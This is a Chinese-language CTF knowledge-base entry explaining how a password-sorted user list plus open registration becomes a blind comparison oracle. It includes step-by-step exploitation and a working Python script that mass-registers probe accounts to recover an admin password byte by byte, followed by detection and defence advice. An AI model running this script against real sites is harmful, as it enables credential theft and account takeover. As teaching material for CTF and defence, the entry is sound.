---
id: ctf-web-order-by-password-sort-position-blind-oracle-register
title: 注册可控密码 + user.php?order=password 列表按密码排序：用新用户行与 admin 行的 HTML 位置比较作布尔 oracle，%xx 编码前缀逐字符二分猜出 admin 密码
type: scenario
domain: ctf
path: ctf/web
technique: order-by-password-sort-position-blind-oracle-register
tags:
- ctf
- web
- oracle
- blind
- sorting
- order-by
- registration
- password
- binary-search
- side-channel
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:19:50+08:00'
  notes: 已对照原文脚本核对二分与位置比较逻辑；未复现。
url: /docs/ctf/web/ctf-web-order-by-password-sort-position-blind-oracle-register/
draft: false
kb_aliases:
- order=password 排序位置盲注
- 注册可控密码 比较 oracle
- 用户列表 排序 位置 二分 密码
- ORDER BY password 位置 布尔盲注
- sort position oracle admin password
- 无注入 排序 侧信道 盲注
---

## 一句话结论

游戏站注册接口 `action.php?action=reg` 的 password 字段可提交经 URL 编码（`%xx`）的任意字符，用户列表页 `user.php?order=password` 又按 password 升序列出所有用户。攻击者每轮注册一个随机用户名的账号、密码填“已猜前缀 + 当前试探字符”，再比较列表 HTML 里 admin 行与新用户行的先后位置：新用户行在 admin 行之前 ⇔ 新密码 < admin 密码。以此作为布尔 oracle 做二分盲注，逐字符还原 admin 的密码（原文脚本末尾给出了得到的 flag）。

## 原理

- **排序输出就是比较 oracle**：`ORDER BY password` 按字符串字典序排序；比较两个用户行在 HTML 中的下标先后（`sss.index(admin行)` 与 `sss.index(usernew)`）就等价于比较两个密码字符串的大小。
- **可注册 = 可控比较基准**：注册密码允许任意字节（`%xx` 经表单解码），每次用随机 13 位用户名注册使页面能定位到自己的行，于是能构造任意字符串当探针。
- **前缀二分**：已知 admin 密码前 i-1 个字符（前缀 P）时，注册密码 `P + chr(mid)`：若 `P+chr(mid) < admin_pw`，说明试探值不大于 admin 密码第 i 个字符（或相等但仍短），据此在 `[0,97]` 上收紧二分；收敛后把该字符以 `%xx` 追加进前缀，进入下一位（原文 `user = user + catch(i, user)`）。
- **`%xx` 编码**：试探的是字节值，部分字符无法直接放进表单或会被框架改写，先写 `%25` 转义 `%` 本身，再用 `%xx` 编码试探字节，服务端表单解析后得到原字节（脚本里 `%` + `hex(mid)` 即此意）。
- **初始前缀**：脚本写死 `user='%44%53%41%38%26%26%21%40%23%24%25'`（解码为 `DSA8&&!@#$%`）作为已知的 admin 密码前缀；原文未说明该前缀的来源。
- **为什么不是 SQLi**：没有任何注入；暴露点是把“按口令字段排序的公开列表 + 可注册任意值”变成了逐字节比较器。

## 触发条件

- 存在公开的“按 password 排序”的用户列表（order 参数可取 password）；
- 注册接口允许任意密码字符串，且新账号会出现在列表里；
- 列表对该会话可见且排序是按字节字典序（注意 MySQL 默认 collation 可能忽略大小写/尾空格，影响比较语义）；
- 目标 admin 密码可打印/已知字符集（原文按 0..97 二分）。

## 利用步骤

1. 打开 `user.php?order=password`，确认按 password 排序，能看到 admin 行与新注册用户行。
2. 准备已知前缀（原文为 `DSA8&&!@#$%` 的 `%xx` 形式）。
3. 对第 i 位：在 `a=0,b=97` 上二分 `mid`；注册 `username=<随机>&password=<前缀>%<hex(mid)>`；取列表页比较 admin 行与新用户行的位置：admin 行在后（`index1 > index2`）→ 试探值偏小 → `b = mid - 1`；否则 `a = mid + 1`。
4. 收敛后取该位字符 `chr(a-1)`，追加 `%<hex(a-1)>` 到前缀，继续下一位。
5. 拼出完整密码后登录 admin 拿 flag。

## PoC

```python
import requests, string, random

SESS = {"PHPSESSID": "<list 页可用的会话>"}
BASE = "http://<target>/web2"

def cmp_probe(prefix_enc, mid):
    # 注册密码 = 前缀 + 试探字节（%xx 形式，%25 已在 prefix 中处理）
    pwd = prefix_enc + '%' + ('%02x' % mid)
    uname = ''.join(random.sample(string.ascii_letters + string.digits, 13))
    requests.post(BASE + "/action.php?action=reg",
                  data='username=%s&password=%s&sex=1&submit=submit' % (uname, pwd),
                  headers={"Content-Type": "application/x-www-form-urlencoded"},
                  cookies=SESS)
    html = requests.get(BASE + "/user.php?order=password", cookies=SESS).content
    i_admin = html.index(b'>admin')        # 原文按 '<td>1</td> ... admin' 模板定位 admin 行
    i_user = html.index(uname.encode())
    return i_admin > i_user                # True: 探针密码 < admin 密码

prefix = '%44%53%41%38%26%26%21%40%23%24%25'   # 已掌握前缀 DSA8&&!@#$%
for pos in range(1, 80):
    a, b = 0, 97
    while a <= b:
        mid = (a + b) // 2
        if cmp_probe(prefix, mid):
            b = mid - 1
        else:
            a = mid + 1
    prefix += '%' + ('%02x' % (a - 1))
    print(pos, prefix)
```

## 变体与关联

- **排序/比较 oracle 类盲注**：[[web-generic-sqli-order-by-union-lexicographic-blind]]（UNION 注入候选串作排序键）、[[web-generic-sqli-orderby-bitwise-or-expression-blind]]、[[web-generic-sqli-postgresql-order-by-case-order-flip-blind]]、[[ctf-web-order-by-row-permutation-combinatorics-single-shot-blind-guess]]。
- **用户名/密码等价绕过族**：[[web-generic-sqli-mysql-trailing-space-pad-constraint-admin-login]]。
- **变体**：任何“按敏感字段排序的公开列表 + 可注册可控值”都能变成比较 oracle（如按 token、按创建顺序）；列表不可见时可用响应长度/状态码/耗时替换位置比较。
- **边界**：需保证注册后目标行确实出现在列表且排序为字节序；MySQL 默认 collation（utf8_general_ci 忽略大小写、忽略尾空格）会让比较结果偏离纯字节序，构造探针时要对齐字符集。

## 检测与防御

- 列表页不要按敏感字段可排序（或只允许白名单列排序）；
- 注册接口限制密码字符集/长度，不把任意字节存成可排序列；口令以哈希存储，排序也只看无关字段；
- 限制注册频率并识别同一会话批量随机注册；admin 口令用足够长随机串。
- 检测：同一会话短时间注册大量随机用户名并反复请求 `order=password`，属典型排序盲注行为。
